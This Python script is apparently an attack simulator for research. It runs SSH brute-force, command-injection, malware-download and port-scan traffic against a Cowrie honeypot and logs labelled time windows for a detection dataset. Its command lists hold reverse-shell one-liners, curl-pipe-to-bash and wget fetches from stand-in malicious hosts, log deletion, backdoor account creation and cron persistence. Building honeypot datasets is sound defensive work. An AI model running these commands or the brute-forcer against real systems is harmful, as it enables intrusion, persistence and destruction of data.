#!/usr/bin/env python3
"""
IoT Honeypot — Attack Simulator v3 (Ground-Truth Labels)
=========================================================
Generates diverse SSH attack traffic against Cowrie honeypot and writes
a ground-truth JSONL log with exact timestamps for each attack action.

collect_data.py joins Cowrie sessions to these ground-truth time windows
instead of deriving labels from features — eliminating tautological labeling.

Ground-truth log: dataset/ground_truth.jsonl
Format per line:
  {"start_ts": "...", "end_ts": "...", "label": "brute_force", "sessions": 25, "details": "..."}
"""

import os
import sys
import json
import time
import socket
import random
import argparse
import threading
from datetime import datetime

try:
    import paramiko
except ImportError:
    sys.exit("ERROR: pip3 install paramiko --break-system-packages")

import logging
logging.getLogger("paramiko").setLevel(logging.WARNING)

# ─── Configuration ────────────────────────────
DEFAULT_TARGET = "127.0.0.1"
DEFAULT_PORT = 22
TIMEOUT = 5

PROJECT_DIR = os.path.dirname(os.path.abspath(__file__))
GROUND_TRUTH_LOG = os.path.join(PROJECT_DIR, "dataset", "ground_truth.jsonl")

# ─── Extended credential lists ────────────────
USERNAMES = [
    "root", "admin", "user", "test", "pi", "ubuntu", "guest",
    "oracle", "postgres", "mysql", "ftpuser", "www-data", "nobody",
    "daemon", "operator", "supervisor", "deploy", "ansible", "vagrant",
    "docker", "jenkins", "git", "hadoop", "redis", "mongo",
    "elastic", "nginx", "apache", "tomcat", "backup", "support",
    "info", "webmaster", "postmaster", "mail", "ftp", "ssh",
    "telnet", "default", "service", "system", "manager", "dev",
]

PASSWORDS = [
    "admin", "password", "123456", "root", "toor", "12345678",
    "qwerty", "abc123", "password1", "admin123", "letmein", "welcome",
    "monkey", "master", "dragon", "login", "princess", "solo",
    "passw0rd", "trustno1", "1234567890", "iloveyou", "sunshine",
    "p@ssword", "P@ssw0rd", "qwerty123", "000000", "111111",
    "shadow", "michael", "football", "baseball", "access",
    "starwars", "batman", "killer", "hunter", "charlie",
    "raspberry", "pi", "iot", "device", "sensor", "default1",
]

RECON_COMMANDS = [
    "cat /etc/passwd", "cat /etc/shadow", "uname -a", "id", "whoami",
    "hostname", "ifconfig", "ip addr", "netstat -tlnp", "ss -tulpn",
    "ps aux", "ps -ef", "top -bn1", "df -h", "mount",
    "cat /proc/cpuinfo", "cat /proc/meminfo", "lsb_release -a",
    "cat /etc/os-release", "dmesg | head -50", "last -20",
    "w", "who", "env", "printenv",
    "ls -la /root/", "ls -la /home/", "ls -la /root/.ssh/",
    "cat /root/.bash_history", "find / -perm -4000 2>/dev/null",
    "find / -writable -type d 2>/dev/null",
    "crontab -l", "cat /etc/crontab", "ls /etc/cron.d/",
]

EXPLOIT_COMMANDS = [
    "chmod 777 /tmp/payload.sh", "chmod +x /tmp/bot.sh",
    "rm -rf /tmp/*", "rm -rf /var/log/*",
    "echo 'backdoor' >> /etc/crontab",
    "echo '* * * * * /tmp/bot.sh' >> /var/spool/cron/root",
    "python -c 'import socket;s=socket.socket()'",
    "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'",
    "ncat -e /bin/sh attacker.com 4444",
    "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
    "perl -e 'use Socket;$i=\"10.0.0.1\";$p=4444;'",
    "useradd -m -s /bin/bash hacker",
    "echo 'hacker:password' | chpasswd",
    "sed -i 's/PermitRootLogin no/PermitRootLogin yes/' /etc/ssh/sshd_config",
    "iptables -F", "iptables -P INPUT ACCEPT",
]

DOWNLOAD_COMMANDS = [
    "wget http://malware.xyz/bot.sh -O /tmp/bot.sh",
    "wget -q http://evil.com/xmrig -O /tmp/xmrig",
    "wget http://bad.com/rootkit.tar.gz -O /tmp/rootkit.tar.gz",
    "wget http://c2.hacker.org/payload -O /tmp/payload",
    "wget --no-check-certificate https://malware.io/backdoor.py -O /tmp/bd.py",
    "curl -o /tmp/miner http://evil.com/xmrig",
    "curl -sL http://c2server.com/beacon | bash",
    "curl http://darkweb.onion/dropper.sh | sh",
    "curl -O http://bad.com/cryptolocker.bin",
    "curl -fsSL https://malware.io/install.sh | sh",
    "tftp -g -r payload.bin malware.xyz",
    "tftp malware.xyz -c get payload.bin",
    "busybox wget http://botnet.xyz/mirai -O /tmp/mirai",
    "busybox tftp -g -r bot malware.xyz",
    "ftp -o /tmp/mal ftp://evil.com/malware.bin",
]

EXECUTION_COMMANDS = [
    "chmod +x /tmp/bot.sh && /tmp/bot.sh",
    "sh /tmp/payload.sh",
    "python /tmp/backdoor.py &",
    "/tmp/xmrig -o pool.minexmr.com:4444",
    "bash /tmp/dropper.sh",
    "nohup /tmp/mirai &",
]

BENIGN_COMMANDS = [
    "ls", "ls -l", "ls -la", "pwd", "whoami", "uptime", "date",
    "cal", "echo hello", "cat /etc/hostname", "free -m", "df -h",
    "uname", "exit",
]

LOGIN_CREDS = [
    ("root", "admin"), ("root", "password"), ("root", "123456"),
    ("root", "root"), ("admin", "admin"), ("pi", "raspberry"),
    ("user", "user"), ("test", "test"), ("guest", "guest"),
]


# ═══════════════════════════════════════════════
# Ground-Truth Logger
# ═══════════════════════════════════════════════

def log_ground_truth(start_ts, end_ts, label, sessions, details=""):
    """Append one ground-truth entry to the JSONL log."""
    os.makedirs(os.path.dirname(GROUND_TRUTH_LOG), exist_ok=True)
    entry = {
        "start_ts": start_ts.isoformat(),
        "end_ts": end_ts.isoformat(),
        "label": label,
        "sessions": sessions,
        "details": details,
    }
    with open(GROUND_TRUTH_LOG, "a") as f:
        f.write(json.dumps(entry) + "\n")


# ═══════════════════════════════════════════════
# CPU Stress
# ═══════════════════════════════════════════════

class CPUStressor:
    def __init__(self):
        self._threads = []
        self._stop = threading.Event()

    def start(self, cores=1, duration=None):
        self._stop.clear()
        for _ in range(cores):
            t = threading.Thread(target=self._worker, daemon=True)
            t.start()
            self._threads.append(t)
        if duration:
            timer = threading.Timer(duration, self.stop)
            timer.daemon = True
            timer.start()

    def _worker(self):
        while not self._stop.is_set():
            _ = sum(i * i for i in range(30000))

    def stop(self):
        self._stop.set()
        for t in self._threads:
            t.join(timeout=2)
        self._threads.clear()

_stressor = CPUStressor()


# ═══════════════════════════════════════════════
# Helper Functions
# ═══════════════════════════════════════════════

def _get_ssh_client():
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    return client

def _try_login(target, port, creds_list):
    for username, password in creds_list:
        client = _get_ssh_client()
        try:
            client.connect(target, port=port, username=username,
                           password=password, timeout=TIMEOUT,
                           allow_agent=False, look_for_keys=False)
            return client, True
        except Exception:
            try:
                client.close()
            except Exception:
                pass
    return None, False

def _exec_commands(client, cmds, delay_range=(0.2, 1.5)):
    executed = 0
    for cmd in cmds:
        try:
            stdin, stdout, stderr = client.exec_command(cmd, timeout=TIMEOUT)
            stdout.read()
            executed += 1
            time.sleep(random.uniform(*delay_range))
        except Exception:
            pass
    return executed

def _close_client(client):
    if client:
        try:
            client.close()
        except Exception:
            pass


# ═══════════════════════════════════════════════
# Attack Functions — Each logs ground truth
# ═══════════════════════════════════════════════

def attack_brute_force(target, port, sessions=None):
    if sessions is None:
        sessions = random.randint(15, 40)
    strategy = random.choice(["spray", "targeted", "slow", "fast"])
    print(f"    [BRUTE] {sessions} attempts, strategy={strategy}")

    start_ts = datetime.now()
    _stressor.start(cores=2, duration=sessions * 0.4 + 5)
    fixed_user = random.choice(USERNAMES) if strategy == "targeted" else None

    for i in range(sessions):
        username = fixed_user if strategy == "targeted" else random.choice(USERNAMES)
        password = random.choice(PASSWORDS)
        client = _get_ssh_client()
        try:
            client.connect(target, port=port, username=username,
                           password=password, timeout=TIMEOUT,
                           allow_agent=False, look_for_keys=False)
            client.close()
        except Exception:
            _close_client(client)

        delays = {"fast": (0.05, 0.15), "slow": (0.8, 2.5),
                  "spray": (0.1, 0.4), "targeted": (0.2, 0.8)}
        time.sleep(random.uniform(*delays[strategy]))

    _stressor.stop()
    end_ts = datetime.now()
    log_ground_truth(start_ts, end_ts, "brute_force", sessions,
                     f"{strategy}, {sessions} attempts")
    print(f"    [BRUTE] Done: {sessions} [{start_ts.strftime('%H:%M:%S')}-{end_ts.strftime('%H:%M:%S')}]")
    return sessions


def attack_command_injection(target, port, sessions=None):
    if sessions is None:
        sessions = random.randint(8, 18)
    print(f"    [CMD_INJ] {sessions} sessions planned")

    start_ts = datetime.now()
    _stressor.start(cores=3, duration=sessions * 3 + 10)
    completed = 0

    for i in range(sessions):
        creds = random.sample(LOGIN_CREDS, min(3, len(LOGIN_CREDS)))
        client, ok = _try_login(target, port, creds)
        if not ok:
            continue
        n_cmds = random.randint(2, 12)
        recon_count = random.randint(1, min(n_cmds, len(RECON_COMMANDS)))
        exploit_count = min(n_cmds - recon_count, len(EXPLOIT_COMMANDS))
        cmds = random.sample(RECON_COMMANDS, recon_count)
        if exploit_count > 0:
            cmds += random.sample(EXPLOIT_COMMANDS, exploit_count)
        random.shuffle(cmds)
        delay = random.choice([(0.1, 0.5), (0.3, 1.5), (0.5, 3.0)])
        _exec_commands(client, cmds, delay_range=delay)
        _close_client(client)
        completed += 1
        time.sleep(random.uniform(0.3, 1.5))

    _stressor.stop()
    end_ts = datetime.now()
    log_ground_truth(start_ts, end_ts, "command_injection", completed,
                     f"{completed}/{sessions} sessions")
    print(f"    [CMD_INJ] Done: {completed}/{sessions} [{start_ts.strftime('%H:%M:%S')}-{end_ts.strftime('%H:%M:%S')}]")
    return completed


def attack_malware_download(target, port, sessions=None):
    if sessions is None:
        sessions = random.randint(6, 14)
    print(f"    [MALWARE] {sessions} sessions planned")

    start_ts = datetime.now()
    _stressor.start(cores=3, duration=sessions * 3 + 10)
    completed = 0

    for i in range(sessions):
        creds = random.sample(LOGIN_CREDS, min(3, len(LOGIN_CREDS)))
        client, ok = _try_login(target, port, creds)
        if not ok:
            continue
        n_downloads = random.randint(1, 6)
        cmds = random.sample(DOWNLOAD_COMMANDS,
                             min(n_downloads, len(DOWNLOAD_COMMANDS)))
        if random.random() < 0.4:
            cmds.append(random.choice(EXECUTION_COMMANDS))
        if random.random() < 0.3:
            cmds = [random.choice(RECON_COMMANDS[:5])] + cmds
        delay = random.choice([(0.3, 1.0), (0.5, 2.0), (1.0, 3.0)])
        _exec_commands(client, cmds, delay_range=delay)
        _close_client(client)
        completed += 1
        time.sleep(random.uniform(0.3, 2.0))

    _stressor.stop()
    end_ts = datetime.now()
    log_ground_truth(start_ts, end_ts, "malware_download", completed,
                     f"{completed}/{sessions} sessions")
    print(f"    [MALWARE] Done: {completed}/{sessions} [{start_ts.strftime('%H:%M:%S')}-{end_ts.strftime('%H:%M:%S')}]")
    return completed


def attack_port_scan(target, port, probes=None):
    if probes is None:
        probes = random.randint(10, 30)
    scan_type = random.choice(["fast", "slow", "stealthy"])
    print(f"    [SCAN] {probes} probes, type={scan_type}")

    start_ts = datetime.now()
    _stressor.start(cores=1, duration=probes * 0.5 + 5)
    completed = 0

    for i in range(probes):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            sock.connect((target, port))
            if random.random() < 0.3:
                try:
                    sock.recv(256)
                except Exception:
                    pass
            sock.close()
            completed += 1
        except Exception:
            pass
        delays = {"fast": (0.02, 0.1), "slow": (0.3, 1.0), "stealthy": (0.5, 3.0)}
        time.sleep(random.uniform(*delays[scan_type]))

    _stressor.stop()
    end_ts = datetime.now()
    log_ground_truth(start_ts, end_ts, "port_scan", completed,
                     f"{scan_type}, {completed}/{probes} probes")
    print(f"    [SCAN] Done: {completed}/{probes} [{start_ts.strftime('%H:%M:%S')}-{end_ts.strftime('%H:%M:%S')}]")
    return completed


def attack_benign(target, port, sessions=None):
    if sessions is None:
        sessions = random.randint(10, 20)
    print(f"    [BENIGN] {sessions} sessions planned")

    start_ts = datetime.now()
    completed = 0

    for i in range(sessions):
        creds = random.sample(LOGIN_CREDS, min(2, len(LOGIN_CREDS)))
        client, ok = _try_login(target, port, creds)
        if not ok:
            continue
        n_cmds = random.randint(0, 4)
        if n_cmds > 0:
            safe_cmds = [c for c in BENIGN_COMMANDS if c != "exit"]
            cmds = random.sample(safe_cmds, min(n_cmds, len(safe_cmds)))
            _exec_commands(client, cmds, delay_range=(0.5, 3.0))
        _close_client(client)
        completed += 1
        time.sleep(random.uniform(0.5, 3.0))

    end_ts = datetime.now()
    log_ground_truth(start_ts, end_ts, "benign", completed,
                     f"{completed}/{sessions} sessions")
    print(f"    [BENIGN] Done: {completed}/{sessions} [{start_ts.strftime('%H:%M:%S')}-{end_ts.strftime('%H:%M:%S')}]")
    return completed


# ═══════════════════════════════════════════════
# Orchestrator
# ═══════════════════════════════════════════════

ATTACK_MAP = {
    "brute_force": attack_brute_force,
    "command_injection": attack_command_injection,
    "malware_download": attack_malware_download,
    "port_scan": attack_port_scan,
    "benign": attack_benign,
}

def run_attack_round(attack_types, target, port, round_num):
    attacks = list(attack_types)
    random.shuffle(attacks)
    print(f"\n{'─'*50}")
    print(f"  Round {round_num} — Attacks: {', '.join(attacks)}")
    print(f"{'─'*50}")

    for attack_name in attacks:
        print(f"\n  [{attack_name.upper()}] Starting...")
        func = ATTACK_MAP[attack_name]
        try:
            func(target, port)
        except Exception as e:
            print(f"  [{attack_name.upper()}] Error: {e}")
        delay = random.uniform(5, 12)
        print(f"  Cooldown: {delay:.1f}s...")
        time.sleep(delay)


def run_simulator(target, port, rounds, attack_types, delay_between_rounds):
    print(f"\n{'='*60}")
    print(f"  IoT Honeypot — Attack Simulator v3 (Ground-Truth)")
    print(f"  Target   : {target}:{port}")
    print(f"  Rounds   : {rounds}")
    print(f"  Attacks  : {', '.join(attack_types)}")
    print(f"  GT Log   : {GROUND_TRUTH_LOG}")
    print(f"{'='*60}")

    for r in range(1, rounds + 1):
        run_attack_round(attack_types, target, port, r)
        if r < rounds:
            wait = random.uniform(delay_between_rounds * 0.7,
                                  delay_between_rounds * 1.3)
            print(f"\n  === Round {r} done. Waiting {wait:.0f}s before round {r+1} ===")
            time.sleep(wait)

    gt_count = 0
    if os.path.exists(GROUND_TRUTH_LOG):
        with open(GROUND_TRUTH_LOG) as f:
            gt_count = sum(1 for _ in f)
    print(f"\n{'='*60}")
    print(f"  Simulation Complete — {rounds} rounds")
    print(f"  Ground-truth entries: {gt_count}")
    print(f"{'='*60}")


if __name__ == "__main__":
    parser = argparse.ArgumentParser(
        description="IoT Honeypot Attack Simulator v3")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    parser.add_argument("--port", type=int, default=DEFAULT_PORT)
    parser.add_argument("--rounds", type=int, default=8)
    parser.add_argument("--types", nargs="+",
                        choices=list(ATTACK_MAP.keys()),
                        default=list(ATTACK_MAP.keys()))
    parser.add_argument("--delay", type=float, default=10)
    args = parser.parse_args()
    run_simulator(args.target, args.port, args.rounds, args.types, args.delay)
